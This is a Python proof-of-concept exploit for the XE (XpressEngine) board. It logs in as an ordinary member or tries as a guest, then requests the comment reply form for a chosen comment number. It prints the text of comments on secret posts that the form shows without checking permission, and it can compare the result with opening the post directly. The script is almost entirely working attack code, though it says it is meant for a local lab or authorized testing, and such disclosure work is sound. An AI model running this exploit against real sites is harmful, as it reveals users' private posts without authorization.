#!/usr/bin/env python3
"""XE board: the comment reply form shows a comment on a secret post without checking permission.

Use only against a local lab you started yourself (docker-compose.yml) or a target you are authorized to test.

  python3 poc.py http://127.0.0.1:8213 --mid qna --comment-srl 900011 \\
      --user attacker@example.com --password attacker-password
"""
import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def text_of(page):
    """Keep only the visible text of the HTML."""
    page = page[page.find("<body"):] if "<body" in page else page
    page = re.sub(r"<(script|style)[\s\S]*?</\1>", " ", page)
    return re.sub(r"\s+", " ", html.unescape(re.sub(r"<[^>]+>", " ", page))).strip()


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="XE address (e.g. http://127.0.0.1:8213)")
    ap.add_argument("--mid", default="qna", help="board mid (default: qna)")
    ap.add_argument("--comment-srl", type=int, required=True, help="number of the comment to read")
    ap.add_argument("--document-srl", type=int, help="number of the post the comment is on (when given, also shows that direct viewing is blocked)")
    ap.add_argument("--user", help="ordinary member id; an email address on 1.5 and later. Omit to try without login")
    ap.add_argument("--password", help="password of that member")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def fetch(path, data=None):
        req = urllib.request.Request(base + path, data=urllib.parse.urlencode(data).encode() if data else None,
                                     headers={"Referer": base + "/"})
        try:
            with opener.open(req, timeout=30) as res:
                return res.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.read().decode("utf-8", "replace")

    fetch("/")
    if args.user:
        fetch("/index.php", {"module": "member", "act": "procMemberLogin",
                             "user_id": args.user, "password": args.password or ""})
        who = text_of(fetch("/index.php?act=dispMemberInfo"))
        if args.user.split("@")[0] not in who:
            print("[-] Login failed (on 1.5 and later, --user takes an email address)")
            return 1
        print("[+] Logged in as %s" % args.user)
    else:
        print("[*] Trying without login (works only when the board lets guests write comments)")

    # Control: the comment must not be visible when the post is opened directly
    direct = None
    if args.document_srl:
        direct = fetch("/index.php?mid=%s&document_srl=%d" % (args.mid, args.document_srl))

    # The reply form prints the parent comment as is, to show which comment is being answered
    page = fetch("/index.php?mid=%s&act=dispBoardReplyComment&comment_srl=%d" % (args.mid, args.comment_srl))
    blocks = re.findall(r'<div class="comment_%d_\d+ xe_content">([\s\S]*?)</div>' % args.comment_srl, page)
    if not blocks:
        print("[-] The comment was not shown:", text_of(page)[:80])
        return 2
    leaked = text_of(blocks[0])
    if direct is not None:
        if leaked in text_of(direct):
            print("[!] This comment is also visible when post %d is opened directly: not a secret post, or the account already has access" % args.document_srl)
        else:
            print("[*] Opening post %d directly does not show this comment" % args.document_srl)
    print("[+] The reply form showed comment %d:" % args.comment_srl)
    print("    " + leaked)
    return 0


if __name__ == "__main__":
    sys.exit(main())
